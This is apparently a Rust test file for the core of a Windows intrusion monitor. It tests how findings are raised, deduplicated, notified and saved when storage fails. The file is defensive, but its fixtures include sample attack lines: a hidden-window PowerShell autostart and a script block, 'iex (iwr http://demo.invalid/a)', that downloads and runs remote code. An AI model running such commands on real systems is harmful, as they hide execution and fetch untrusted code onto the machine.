//! The core with a real store, and with a store that fails.

use std::path::Path;

use tripwarden_core::{
    Action, AnalysisOutcome, AutostartEntry, AutostartKind, Change, Clue, Event, EventKind,
    ExclusionKind, FileAnalysis, FileFacts, Finding, KnownMalware, Level, MalwareSource,
    ProcessKey, RuleId, Sha256, Signature, Subject, Timestamp, Weight, WinPath,
};
use tripwarden_protocol::{Caller, FindingSummary, News, Part, Request, Response, Status};
use tripwarden_rules::SystemFolders;
use tripwarden_store::{MAX_FINDINGS, State, Store};

use crate::archive::MAX_UNSAVED;
use crate::{CheckProgress, Core, CoreConfig, OpenError, Output, Reply};

pub(crate) const SECOND: i64 = 1_000;
pub(crate) const DAY: i64 = 86_400 * SECOND;

pub(crate) fn at(seconds: i64) -> Timestamp {
    Timestamp(1_800_000_000_000 + seconds * SECOND)
}

pub(crate) fn config(dir: &Path) -> CoreConfig {
    CoreConfig {
        dir: dir.to_owned(),
        folders: SystemFolders::default(),
        separators: Vec::new(),
    }
}

pub(crate) fn open(dir: &Path, now: Timestamp) -> Core {
    Core::open(config(dir), now).unwrap().0
}

pub(crate) fn exclusion(change: Change, value: &str) -> EventKind {
    EventKind::DefenderExclusion {
        change,
        kind: ExclusionKind::Path,
        value: value.into(),
        suspects: Vec::new(),
    }
}

/// An autostart entry that hides what it runs: a clue by itself.
pub(crate) fn autostart(change: Change, name: &str) -> EventKind {
    EventKind::Autostart {
        change,
        entry: AutostartEntry {
            kind: AutostartKind::RunKey,
            location: r"HKU\S-1-5-21-1\Run".into(),
            name: name.into(),
            command: "powershell -w hidden -File demo.ps1".into(),
            target: None,
        },
        suspects: Vec::new(),
    }
}

pub(crate) fn process(pid: u32) -> ProcessKey {
    ProcessKey {
        pid,
        started: at(0),
    }
}

/// A PowerShell with a hidden window: one medium clue.
pub(crate) fn hidden_powershell(pid: u32) -> EventKind {
    EventKind::ProcessStarted {
        process: process(pid),
        parent: None,
        image: Some(WinPath::new(
            r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
        )),
        command_line: Some("powershell -w hidden -File demo.ps1".into()),
    }
}

/// An unsigned program in a temporary folder.
pub(crate) fn unsigned(pid: u32, name: &str, content: u8) -> [EventKind; 2] {
    let path = WinPath::new(format!(r"C:\Users\user\AppData\Local\Temp\{name}"));
    [
        EventKind::ProcessStarted {
            process: process(pid),
            parent: None,
            image: Some(path.clone()),
            command_line: None,
        },
        EventKind::FileFacts {
            facts: FileFacts {
                real_path: None,
                path,
                sha256: Some(Sha256([content; 32])),
                signature: Some(Signature::Unsigned),
                from_internet: None,
                hidden: None,
                unexamined: None,
            },
        },
    ]
}

/// Asks for something that is answered at once, with nothing to do on the PC.
pub(crate) fn answer(
    core: &mut Core,
    now: Timestamp,
    request: &Request,
    caller: Caller,
) -> (Response, Vec<Output>) {
    let (reply, outputs) = core.handle(request, caller, now);
    let to_do = |output: &Output| matches!(output, Output::Job(_));
    assert!(!outputs.iter().any(to_do), "{outputs:?}");
    match reply {
        Reply::Now(response) => (response, outputs),
        Reply::Later(_) => panic!("{request:?} has to wait"),
    }
}

pub(crate) fn see(core: &mut Core, now: Timestamp, kind: EventKind) -> Vec<Output> {
    core.observe(&Event { at: now, kind }, now)
}

pub(crate) fn notified(outputs: &[Output]) -> Vec<(u64, Level)> {
    outputs
        .iter()
        .filter_map(|output| match output {
            Output::Notify { finding, level, .. } => Some((*finding, *level)),
            _ => None,
        })
        .collect()
}

pub(crate) fn news(outputs: &[Output]) -> Vec<&FindingSummary> {
    outputs
        .iter()
        .filter_map(|output| match output {
            Output::News(News::Finding(summary)) => Some(summary),
            _ => None,
        })
        .collect()
}

pub(crate) fn statuses(outputs: &[Output]) -> Vec<&Status> {
    outputs
        .iter()
        .filter_map(|output| match output {
            Output::News(News::Status(status)) => Some(status),
            _ => None,
        })
        .collect()
}

pub(crate) fn asked(outputs: &[Output]) -> Vec<&str> {
    outputs
        .iter()
        .filter_map(|output| match output {
            Output::Analyze { path, .. } => Some(path.text.as_str()),
            _ => None,
        })
        .collect()
}

/// What the store holds, by id: state and content.
pub(crate) fn stored(dir: &Path) -> Vec<(State, tripwarden_core::Finding)> {
    let (store, _) = Store::open(dir, at(0)).unwrap();
    let mut all: Vec<_> = store
        .findings(None, usize::MAX)
        .into_iter()
        .map(|entry| {
            (
                entry.state,
                store.finding(entry.id).unwrap().unwrap().finding,
            )
        })
        .collect();
    all.sort_by_key(|(_, finding)| finding.id);
    all
}

pub(crate) fn ids_in(dir: &Path, state: State) -> Vec<u64> {
    stored(dir)
        .iter()
        .filter(|(other, _)| *other == state)
        .map(|(_, finding)| finding.id)
        .collect()
}

#[test]
fn a_wrong_windows_folder_is_refused_at_once() {
    let dir = tempfile::tempdir().unwrap();
    for windows in ["", r"C:\", "Windows", r"\\server\share"] {
        let mut config = config(dir.path());
        config.folders.windows = windows.into();
        let error = Core::open(config, at(0)).err();
        assert_eq!(error, Some(OpenError::InvalidWindowsFolder), "{windows}");
    }
}

#[test]
fn a_finding_is_saved_told_and_not_repeated() {
    let dir = tempfile::tempdir().unwrap();
    let (mut core, first) = Core::open(config(dir.path()), at(0)).unwrap();
    let [Output::SettingsChanged(settings)] = first.as_slice() else {
        panic!("{first:?}");
    };
    assert!(settings.observe_only, "nothing is touched at first");

    // Only information: in the list, without a notification.
    let info = see(
        &mut core,
        at(1),
        exclusion(Change::Added, r"C:\Projects\demo"),
    );
    assert_eq!(news(&info).len(), 1);
    assert_eq!(notified(&info), []);

    let bad = see(&mut core, at(2), exclusion(Change::Added, r"C:\"));
    assert_eq!(notified(&bad), [(2, Level::High)]);
    let summary = news(&bad)[0];
    assert_eq!((summary.id, summary.level), (2, Level::High));
    assert_eq!((summary.first_at, summary.last_at), (at(2), at(2)));

    // The same again says nothing.
    let again = see(&mut core, at(3), exclusion(Change::Present, r"C:\"));
    assert_eq!(again, []);
    let revision = summary.revision;
    assert!(core.close(at(4)));
    let (store, _) = Store::open(dir.path(), at(5)).unwrap();
    assert_eq!(store.finding(2).unwrap().unwrap().entry.revision, revision);
    assert_eq!(store.last_id(), 2);
}

#[test]
fn a_finding_is_told_again_only_when_its_level_rises() {
    let dir = tempfile::tempdir().unwrap();
    let mut core = open(dir.path(), at(0));
    let outputs = see(&mut core, at(1), hidden_powershell(10));
    assert_eq!(notified(&outputs), [(1, Level::Review)]);
    let text = "iex (iwr http://demo.invalid/a)".to_owned();
    let script = EventKind::ScriptBlock {
        process: Some(process(10)),
        text,
        truncated: false,
    };
    assert_eq!(notified(&see(&mut core, at(2), script)), []);
    // One of the programs it starts is unsigned and in a temporary folder.
    let [mut start, facts] = unsigned(11, "a.exe", 1);
    if let EventKind::ProcessStarted { parent, .. } = &mut start {
        *parent = Some(process(10));
    }
    see(&mut core, at(3), start);
    let outputs = see(&mut core, at(3), facts);
    assert_eq!(notified(&outputs), [(1, Level::High)]);
}

#[test]
fn restarting_many_times_leaves_one_finding_and_no_notification() {
    let dir = tempfile::tempdir().unwrap();
    let mut core = open(dir.path(), at(0));
    let kinds = [
        autostart(Change::Present, "Demo"),
        exclusion(Change::Present, r"C:\"),
    ];
    for kind in kinds.clone() {
        see(&mut core, at(1), kind);
    }
    core.inventory_read();
    // The second one was waiting.
    assert_eq!(notified(&core.tick(at(62))).len(), 1);
    assert!(core.close(at(63)));
    for run in 1..5 {
        let mut core = open(dir.path(), at(run * 1_000));
        for kind in kinds.clone() {
            let outputs = see(&mut core, at(run * 1_000 + 1), kind);
            assert_eq!(notified(&outputs), []);
        }
        assert_eq!(core.status().open_high + core.status().open_review, 2);
        assert!(core.close(at(run * 1_000 + 200)));
    }
    assert_eq!(ids_in(dir.path(), State::Open), [9, 10]);
}

#[test]
fn a_finding_that_takes_the_place_of_another_keeps_saying_so() {
    let dir = tempfile::tempdir().unwrap();
    let mut core = open(dir.path(), at(0));
    see(&mut core, at(1), exclusion(Change::Added, r"C:\"));
    core.inventory_read();
    assert!(core.close(at(2)));
    let mut core = open(dir.path(), at(100));
    let outputs = see(&mut core, at(101), exclusion(Change::Present, r"C:\"));
    let told: Vec<_> = news(&outputs).iter().map(|n| (n.id, n.state)).collect();
    let (open, replaced) = (
        tripwarden_protocol::State::Open,
        tripwarden_protocol::State::Superseded,
    );
    assert_eq!(told, [(1, replaced), (2, open)]);
    // A later version, without the action, still names the one it replaced.
    see(&mut core, at(170), exclusion(Change::Removed, r"C:\"));
    let last = core.archive.finding(2).unwrap().unwrap().finding;
    assert_eq!((last.actions.len(), last.supersedes), (0, vec![1]));
}

#[test]
fn what_continues_an_open_finding_after_days_is_not_told_as_new() {
    let dir = tempfile::tempdir().unwrap();
    let mut core = open(dir.path(), at(0));
    let first = see(&mut core, at(1), exclusion(Change::Present, r"C:\"));
    assert_eq!(notified(&first), [(1, Level::High)]);
    // Two days on: the rules have closed the first and start another in its place.
    for seconds in [0, 1, 60] {
        see(&mut core, at(2 * 86_400 + seconds), hidden_powershell(10));
    }
    let later = see(
        &mut core,
        at(2 * 86_400 + 61),
        exclusion(Change::Added, r"C:\"),
    );
    let newest = news(&later).last().unwrap().id;
    assert!(newest > 1);
    assert_eq!(core.findings.state(1), Some(State::Superseded));
    assert_eq!(notified(&later), []);
    assert_eq!(notified(&core.tick(at(3 * 86_400))), []);
}

#[test]
fn after_a_restart_a_finding_made_of_the_same_pieces_is_not_told() {
    let dir = tempfile::tempdir().unwrap();
    let [start, facts] = unsigned(10, "a.exe", 1);
    let result = |name: &str| EventKind::FileAnalysis {
        analysis: FileAnalysis {
            path: WinPath::new(r"C:\Users\user\AppData\Local\Temp\a.exe"),
            sha256: Some(Sha256([1; 32])),
            outcome: AnalysisOutcome::Completed { yara: Vec::new() },
            known: Some(KnownMalware {
                name: Some(name.into()),
                source: MalwareSource::HashList,
            }),
        },
    };
    let kinds = [start, facts, result("Demo")];
    let mut core = open(dir.path(), at(0));
    let mut told = Vec::new();
    for kind in kinds.clone() {
        told.extend(notified(&see(&mut core, at(1), kind)));
    }
    assert_eq!(told, [(1, Level::High)]);
    assert!(core.close(at(2)));

    let mut core = open(dir.path(), at(100));
    for kind in kinds {
        assert_eq!(notified(&see(&mut core, at(101), kind)), []);
    }
    // Something more about it is news only if it makes it worse, as in the same run.
    assert_eq!(notified(&core.tick(at(500))), []);
    // The same program started again is another matter.
    let [start, facts] = unsigned(99, "a.exe", 1);
    let mut told = notified(&see(&mut core, at(1_000), start));
    told.extend(notified(&see(&mut core, at(1_000), facts)));
    assert_eq!(told.len(), 1);
}

#[test]
fn what_was_resolved_stays_so_until_it_comes_back() {
    let dir = tempfile::tempdir().unwrap();
    let mut core = open(dir.path(), at(0));
    see(&mut core, at(1), exclusion(Change::Added, r"C:\"));
    core.inventory_read();
    let mut out = Vec::new();
    core.set_state(1, State::Resolved, at(2), &mut out).unwrap();
    assert_eq!(news(&out).len(), 1);
    // The collector sees it go: the action is no longer proposed, and nothing reopens.
    let outputs = see(&mut core, at(70), exclusion(Change::Removed, r"C:\"));
    assert_eq!(
        news(&outputs)[0].state,
        tripwarden_protocol::State::Resolved
    );
    assert_eq!(notified(&outputs), []);
    // It comes back.
    let outputs = see(&mut core, at(100), exclusion(Change::Added, r"C:\"));
    assert_eq!(news(&outputs)[0].state, tripwarden_protocol::State::Open);
    assert_eq!(notified(&outputs), [(1, Level::High)]);

    // The same while the service was off.
    core.set_state(1, State::Resolved, at(101), &mut out)
        .unwrap();
    see(&mut core, at(102), exclusion(Change::Removed, r"C:\"));
    assert!(core.close(at(103)));
    let mut core = open(dir.path(), at(200));
    let outputs = see(&mut core, at(201), exclusion(Change::Present, r"C:\"));
    assert_eq!(notified(&outputs), [(2, Level::High)]);
}

#[test]
fn what_was_resolved_is_told_when_it_comes_back_with_a_new_action() {
    let path = WinPath::new(r"C:\Users\user\a.exe");
    let quarantine = Action::Quarantine {
        path: path.clone(),
        sha256: Sha256([1; 32]),
    };
    let finding = |id, actions: &[Action]| Finding {
        id,
        level: Level::Review,
        clues: vec![Clue {
            rule: RuleId::YaraMatch,
            weight: Weight::Medium,
            at: at(0),
            subject: Subject::File(path.clone()),
            detail: None,
            change: None,
        }],
        programs: Vec::new(),
        files: Vec::new(),
        actions: actions.to_vec(),
        proxy_programs: Vec::new(),
        supersedes: Vec::new(),
    };
    let more = [quarantine.clone(), Action::EnableDefender];
    // In the same run it keeps its number; after a restart it has a new one.
    for restarted in [false, true] {
        let dir = tempfile::tempdir().unwrap();
        let mut core = open(dir.path(), at(0));
        let mut out = Vec::new();
        let first = finding(1, std::slice::from_ref(&quarantine));
        core.accept(first, at(0), &mut out);
        core.set_state(1, State::Resolved, at(1), &mut out).unwrap();
        if restarted {
            assert!(core.close(at(2)));
            core = open(dir.path(), at(100));
        }
        let id = if restarted { 2 } else { 1 };
        let mut out = Vec::new();
        core.accept(finding(id, &more), at(100), &mut out);
        assert_eq!(notified(&out), [(id, Level::Review)], "{restarted}");
        assert_eq!(core.status().open_review, 1);
    }
}

#[test]
fn a_closed_finding_found_again_from_history_stays_closed() {
    for state in [State::Resolved, State::Ignored] {
        let dir = tempfile::tempdir().unwrap();
        let detection = |threat: &str| EventKind::DefenderDetection {
            threat: threat.into(),
            target: None,
        };
        let history = |core: &mut Core, now, threat| {
            let mut out = Vec::new();
            for seconds in 0..3 {
                let event = Event {
                    at: at(seconds),
                    kind: detection(threat),
                };
                out.extend(core.observe(&event, now));
            }
            out
        };
        let mut core = open(dir.path(), at(10));
        assert_eq!(notified(&history(&mut core, at(10), "Demo")).len(), 1);
        core.set_state(1, state, at(11), &mut Vec::new()).unwrap();
        assert!(core.close(at(12)));

        let mut core = open(dir.path(), at(100));
        let outputs = history(&mut core, at(100), "Demo");
        assert_eq!(notified(&outputs), []);
        assert_eq!(core.status().open_high, 0);
        // Another threat has the same rule and the same subject, and is not the same finding.
        assert_eq!(notified(&history(&mut core, at(101), "Other")).len(), 1);
        assert!(core.close(at(102)));
        assert_eq!(ids_in(dir.path(), state), [1, 2]);
    }
}

#[test]
fn a_closed_finding_whose_level_rises_is_open_again() {
    let finding = |id, level, weight| Finding {
        id,
        level,
        clues: vec![Clue {
            rule: RuleId::YaraMatch,
            weight,
            at: at(0),
            subject: Subject::File(WinPath::new(r"C:\Users\user\a.exe")),
            detail: None,
            change: None,
        }],
        programs: Vec::new(),
        files: Vec::new(),
        actions: Vec::new(),
        proxy_programs: Vec::new(),
        supersedes: Vec::new(),
    };
    for state in [State::Resolved, State::Ignored] {
        // In the same run it keeps its number; after a restart it has a new one.
        for restarted in [false, true] {
            let dir = tempfile::tempdir().unwrap();
            let mut core = open(dir.path(), at(0));
            let mut out = Vec::new();
            core.accept(finding(1, Level::Info, Weight::Weak), at(0), &mut out);
            core.set_state(1, state, at(1), &mut out).unwrap();
            assert_eq!(notified(&out), []);
            if restarted {
                assert!(core.close(at(2)));
                core = open(dir.path(), at(3));
            }
            let id = if restarted { 2 } else { 1 };
            core.accept(finding(id, Level::Review, Weight::Medium), at(4), &mut out);
            assert_eq!(notified(&out), [(id, Level::Review)]);
            assert_eq!(core.status().open_review, 1);
            assert!(core.close(at(5)));
        }
    }
}

#[test]
fn an_interruption_while_first_listing_does_not_make_the_rest_look_added() {
    let kinds: Vec<EventKind> = (0..5)
        .map(|number| autostart(Change::Present, &number.to_string()))
        .collect();
    for seen in 0..=kinds.len() {
        let dir = tempfile::tempdir().unwrap();
        let mut core = open(dir.path(), at(0));
        for kind in &kinds[..seen] {
            see(&mut core, at(1), kind.clone());
            core.tick(at(20));
        }
        assert_eq!(core.inventory(), None);
        drop(core);
        let mut core = open(dir.path(), at(100));
        for kind in &kinds {
            see(&mut core, at(101), kind.clone());
        }
        core.inventory_read();
        core.tick(at(102));
        drop(core);
        for (_, finding) in stored(dir.path()) {
            assert_eq!(finding.clues[0].change, Some(Change::Present));
        }
        // From now on, what is missing was added.
        let mut core = open(dir.path(), at(200));
        see(&mut core, at(201), autostart(Change::Present, "New"));
        see(&mut core, at(201), autostart(Change::Present, "4"));
        drop(core);
        let all = stored(dir.path());
        let changes: Vec<_> = all[all.len() - 2..]
            .iter()
            .map(|(_, finding)| finding.clues[0].change)
            .collect();
        assert_eq!(changes, [Some(Change::Added), Some(Change::Present)]);
    }
}

#[test]
fn information_makes_room_for_what_matters() {
    let dir = tempfile::tempdir().unwrap();
    let mut core = open(dir.path(), at(0));
    let count = u64::try_from(MAX_FINDINGS).unwrap() + 50;
    for number in 0..count {
        let value = format!(r"C:\Projects\{number}");
        see(&mut core, at(1), exclusion(Change::Added, &value));
    }
    let outputs = see(&mut core, at(2), exclusion(Change::Added, r"C:\"));
    assert_eq!(notified(&outputs), [(count + 1, Level::High)]);
    core.tick(at(3));
    assert_eq!(core.status().failed_parts, []);
    assert!(core.close(at(4)));
    let all = stored(dir.path());
    assert_eq!(all.len(), MAX_FINDINGS);
    assert_eq!(all.last().unwrap().1.level, Level::High);
}

#[test]
fn a_store_full_of_open_findings_still_tells_of_new_ones() {
    let dir = tempfile::tempdir().unwrap();
    let mut core = open(dir.path(), at(0));
    let mut told = 0;
    let count = MAX_FINDINGS + MAX_UNSAVED + 100;
    for number in 0..count {
        let now = at(i64::try_from(number).unwrap() * 61);
        let outputs = see(
            &mut core,
            now,
            autostart(Change::Added, &number.to_string()),
        );
        told += notified(&outputs).len();
    }
    assert_eq!(told, count);
    assert_eq!(core.status().failed_parts, [Part::Store]);
    assert_eq!(core.archive.waiting().len(), MAX_UNSAVED);
}

/// What happens in the tests of a failing store.
fn story() -> Vec<(i64, EventKind)> {
    let [start, facts] = unsigned(20, "a.exe", 1);
    vec![
        (1, exclusion(Change::Added, r"C:\Projects\demo")),
        (2, hidden_powershell(10)),
        (3, start),
        (3, facts),
        (4, exclusion(Change::Added, r"C:\")),
        // These only take something away: said at once when a minute has passed.
        (
            65,
            EventKind::ProcessEnded {
                process: process(10),
            },
        ),
        (66, exclusion(Change::Removed, r"C:\")),
        (67, autostart(Change::Added, "Demo")),
    ]
}

#[test]
fn a_disk_full_at_any_write_loses_nothing_once_there_is_room() {
    let healthy = tempfile::tempdir().unwrap();
    let mut core = open(healthy.path(), at(0));
    let mut expected = Vec::new();
    for (seconds, kind) in story() {
        expected.extend(notified(&see(&mut core, at(seconds), kind)));
    }
    assert!(core.close(at(68)));
    let expected_content = stored(healthy.path());

    for room in 0..30 {
        let dir = tempfile::tempdir().unwrap();
        let mut core = open(dir.path(), at(0));
        core.archive.fault.room = Some(room);
        let mut told = Vec::new();
        for (seconds, kind) in story() {
            let outputs = see(&mut core, at(seconds), kind);
            assert!(!news(&outputs).is_empty() || seconds == 3);
            told.extend(notified(&outputs));
        }
        assert_eq!(told, expected, "room {room}");
        core.inventory_read();
        core.tick(at(69));
        let failing = core.status().failed_parts == [Part::Store];
        assert_eq!(failing, core.archive.is_failing());
        assert!(failing || room > 14, "room {room}");
        // Every finding can be read, saved or not.
        for (_, finding) in &expected_content {
            let found = core.archive.finding(finding.id).unwrap().unwrap();
            assert_eq!(found.finding, *finding, "room {room}");
        }

        core.archive.fault.room = None;
        let outputs = core.tick(at(90));
        assert_eq!(core.status().failed_parts, [], "room {room}");
        assert_eq!(!statuses(&outputs).is_empty(), failing);
        // Nothing is left to do.
        assert_eq!(
            core.tick(at(120))
                .iter()
                .filter(|o| matches!(o, Output::News(_)))
                .count(),
            0
        );
        assert!(core.close(at(121)));
        assert_eq!(stored(dir.path()), expected_content, "room {room}");
        let (store, _) = Store::open(dir.path(), at(122)).unwrap();
        assert_eq!(store.inventory().unwrap().unwrap().autostarts.len(), 1);
    }
}

#[test]
fn after_a_failed_sync_the_store_is_opened_again_and_completed() {
    let dir = tempfile::tempdir().unwrap();
    let mut core = open(dir.path(), at(0));
    see(&mut core, at(1), exclusion(Change::Added, r"C:\"));
    core.inventory_read();
    core.archive.fault.sync = true;
    let outputs = core.tick(at(2));
    assert_eq!(statuses(&outputs)[0].failed_parts, [Part::Store]);
    let outputs = see(&mut core, at(3), hidden_powershell(10));
    assert_eq!(news(&outputs).len(), 1);
    // Opened again, but the disk still fails.
    core.tick(at(20));
    assert_eq!(core.status().failed_parts, [Part::Store]);
    // The one written before the failure may be lost too.
    assert_eq!(core.archive.waiting(), [1, 2]);
    assert!(core.inventory.is_unsaved());
    core.archive.fault.sync = false;
    core.tick(at(40));
    assert_eq!(core.status().failed_parts, []);
    assert!(core.close(at(41)));
    assert_eq!(ids_in(dir.path(), State::Open), [1, 2]);
}

#[test]
fn a_store_that_cannot_be_read_does_not_stop_protection() {
    let parent = tempfile::tempdir().unwrap();
    let dir = parent.path().join("data");
    let mut core = open(&dir, at(0));
    assert_eq!(core.status().failed_parts, [Part::Store]);
    let outputs = see(&mut core, at(1), exclusion(Change::Added, r"C:\"));
    let id = notified(&outputs)[0].0;

    // It comes back with what an earlier run had left in it.
    std::fs::create_dir(&dir).unwrap();
    let mut earlier = open(&dir, at(-100));
    see(&mut earlier, at(-99), autostart(Change::Added, "Demo"));
    earlier.inventory_read();
    assert!(earlier.close(at(-98)));
    core.tick(at(20));
    assert_eq!(core.status().failed_parts, []);
    assert_eq!((core.status().open_high, core.status().open_review), (2, 0));
    assert!(core.close(at(21)));
    assert_eq!(ids_in(&dir, State::Open), [1, id]);
}

#[test]
fn a_store_whose_ids_would_clash_is_left_alone() {
    let parent = tempfile::tempdir().unwrap();
    let dir = parent.path().join("data");
    let mut core = open(&dir, at(0));
    see(&mut core, at(1), exclusion(Change::Added, r"C:\"));
    std::fs::create_dir(&dir).unwrap();
    let (mut store, _) = Store::open(&dir, at(0)).unwrap();
    store
        .raise_last_id(u64::try_from(at(5).0).unwrap())
        .unwrap();
    store.flush().unwrap();
    drop(store);
    for seconds in [20, 40, 60] {
        core.tick(at(seconds));
        assert_eq!(core.status().failed_parts, [Part::Store]);
    }
    assert!(!core.close(at(61)));
    assert_eq!(stored(&dir), []);
    // The next run starts above them.
    let mut core = open(&dir, at(100));
    see(&mut core, at(101), exclusion(Change::Added, r"C:\"));
    assert_eq!(core.status().failed_parts, []);
}

#[test]
fn files_are_analysed_one_at_a_time_and_copies_get_the_result() {
    let dir = tempfile::tempdir().unwrap();
    let mut core = open(dir.path(), at(0));
    let mut outputs = Vec::new();
    for (pid, name) in [(1, "svchost.exe"), (2, "lsass.exe"), (3, "csrss.exe")] {
        for kind in unsigned(pid, name, 7) {
            outputs.extend(see(&mut core, at(1), kind));
        }
    }
    let path = r"C:\Users\user\AppData\Local\Temp\svchost.exe";
    assert_eq!(asked(&outputs), [path]);
    let analysis = FileAnalysis {
        path: WinPath::new(path),
        sha256: Some(Sha256([7; 32])),
        outcome: AnalysisOutcome::Completed { yara: Vec::new() },
        known: Some(KnownMalware {
            name: None,
            source: MalwareSource::HashList,
        }),
    };
    let outputs = core.result(analysis, at(2));
    assert_eq!(asked(&outputs), [] as [&str; 0]);
    let named = |id: u64| {
        let finding = core.archive.finding(id).unwrap().unwrap().finding;
        finding
            .clues
            .iter()
            .any(|clue| clue.rule == RuleId::KnownMalware)
    };
    let known = news(&outputs).iter().filter(|news| named(news.id)).count();
    assert_eq!(known, 3, "{outputs:?}");
    // One more copy, seen when the result is known already.
    let mut outputs = Vec::new();
    for kind in unsigned(5, "wininit.exe", 7) {
        outputs.extend(see(&mut core, at(3), kind));
    }
    let last = news(&outputs).last().unwrap().id;
    let last = core.archive.finding(last).unwrap().unwrap().finding;
    assert!(
        last.clues
            .iter()
            .any(|clue| clue.rule == RuleId::KnownMalware)
    );
    // With the analyzer out of order nothing is asked, until it works again.
    core.part_failed(Part::Analyzer, true);
    for kind in unsigned(4, "smss.exe", 8) {
        assert_eq!(asked(&see(&mut core, at(3), kind)), [] as [&str; 0]);
    }
    core.part_failed(Part::Analyzer, false);
    assert_eq!(asked(&core.tick(at(4))).len(), 1);
}

#[test]
fn the_status_is_told_when_it_changes_and_losses_last_until_a_full_check() {
    let dir = tempfile::tempdir().unwrap();
    let mut core = open(dir.path(), at(0));
    assert_eq!(core.tick(at(1)), []);
    let outputs = core.part_failed(Part::Collector, true);
    assert!(!statuses(&outputs)[0].protecting);
    assert_eq!(core.part_failed(Part::Collector, true), []);
    core.part_failed(Part::Collector, false);

    core.lost(u64::MAX - 5);
    see(&mut core, at(2), EventKind::EventsLost { count: 3 });
    let outputs = core.tick(at(3));
    assert_eq!(statuses(&outputs)[0].lost_events, u64::MAX - 2);
    core.lost(100);
    assert_eq!(core.status().lost_events, u64::MAX);

    core.check(CheckProgress::Running { done: 0, total: 10 });
    assert!(core.status().check_running);
    core.check(CheckProgress::Stopped);
    assert_eq!(core.status().lost_events, u64::MAX);
    assert!(!core.status().check_running);

    let dir = tempfile::tempdir().unwrap();
    let mut core = open(dir.path(), at(0));
    core.lost(5);
    let progress = CheckProgress::Running { done: 1, total: 10 };
    assert_eq!(core.check(progress).len(), 2);
    assert_eq!(core.check(progress), []);
    // Lost while the check was reading.
    core.lost(2);
    core.check(CheckProgress::Complete);
    assert_eq!(core.status().lost_events, 2);
}

#[test]
fn hostile_values_never_panic() {
    let dir = tempfile::tempdir().unwrap();
    let mut core = open(dir.path(), at(0));
    let times = [i64::MIN, i64::MAX, 0, -1, at(DAY).0, at(-DAY).0, i64::MAX];
    let long = "x".repeat(5_000);
    let odd = [
        "",
        "\\",
        "\\\\",
        "C:",
        "C:\\",
        "\u{fffd}\0",
        "-w hidden",
        &long,
    ];
    for &time in &times {
        for &now in &times {
            let now = Timestamp(now);
            for text in odd {
                let path = WinPath::new(text);
                let mut kinds = vec![
                    exclusion(Change::Added, text),
                    exclusion(Change::Removed, text),
                    autostart(Change::Added, text),
                    EventKind::DefenderDetection {
                        threat: text.into(),
                        target: None,
                    },
                    EventKind::EventsLost { count: u64::MAX },
                    EventKind::ProcessStarted {
                        process: ProcessKey {
                            pid: u32::MAX,
                            started: Timestamp(time),
                        },
                        parent: None,
                        image: Some(path.clone()),
                        command_line: Some(text.into()),
                    },
                ];
                kinds.push(EventKind::FileAnalysis {
                    analysis: FileAnalysis {
                        path: path.clone(),
                        sha256: None,
                        outcome: AnalysisOutcome::NotAnalyzed {
                            reason: text.into(),
                        },
                        known: Some(KnownMalware {
                            name: Some(text.into()),
                            source: MalwareSource::Defender,
                        }),
                    },
                });
                for kind in kinds {
                    let at = Timestamp(time);
                    core.observe(&Event { at, kind }, now);
                }
            }
            core.tick(now);
        }
    }
    core.close(at(0));
}

#[test]
fn a_store_of_an_older_version_is_only_read_until_it_can_be_converted() {
    let dir = tempfile::tempdir().unwrap();
    let mut core = open(dir.path(), at(0));
    see(&mut core, at(1), exclusion(Change::Added, r"C:\"));
    core.inventory_read();
    assert!(core.close(at(2)));

    let log = dir.path().join("store-1.log");
    let bytes = std::fs::read(&log).unwrap();
    let rest = bytes.iter().position(|&byte| byte == b'\n').unwrap() + 1;
    // The first line as the older version wrote it.
    let header = r#"{"revision":0,"id":0,"record":{"header":{"version":1}}}"#;
    let mut old = format!("{} e80af02f5d7dbd4a {header}\n", header.len()).into_bytes();
    old.extend_from_slice(&bytes[rest..]);
    std::fs::write(&log, &old).unwrap();
    // Something in the way of the new file.
    let in_the_way = dir.path().join("store-2.log");
    std::fs::create_dir(&in_the_way).unwrap();

    let mut core = open(dir.path(), at(10));
    assert_eq!(core.status().failed_parts, [Part::Store]);
    let outputs = see(&mut core, at(11), autostart(Change::Added, "Demo"));
    assert_eq!(notified(&outputs).len(), 1);
    core.tick(at(30));
    assert_eq!(core.status().failed_parts, [Part::Store]);
    assert_eq!(std::fs::read(&log).unwrap(), old);

    std::fs::remove_dir(&in_the_way).unwrap();
    core.tick(at(50));
    assert_eq!(core.status().failed_parts, []);
    assert!(core.close(at(51)));
    assert_eq!(ids_in(dir.path(), State::Open), [1, 2]);
    assert!(!log.exists());
}
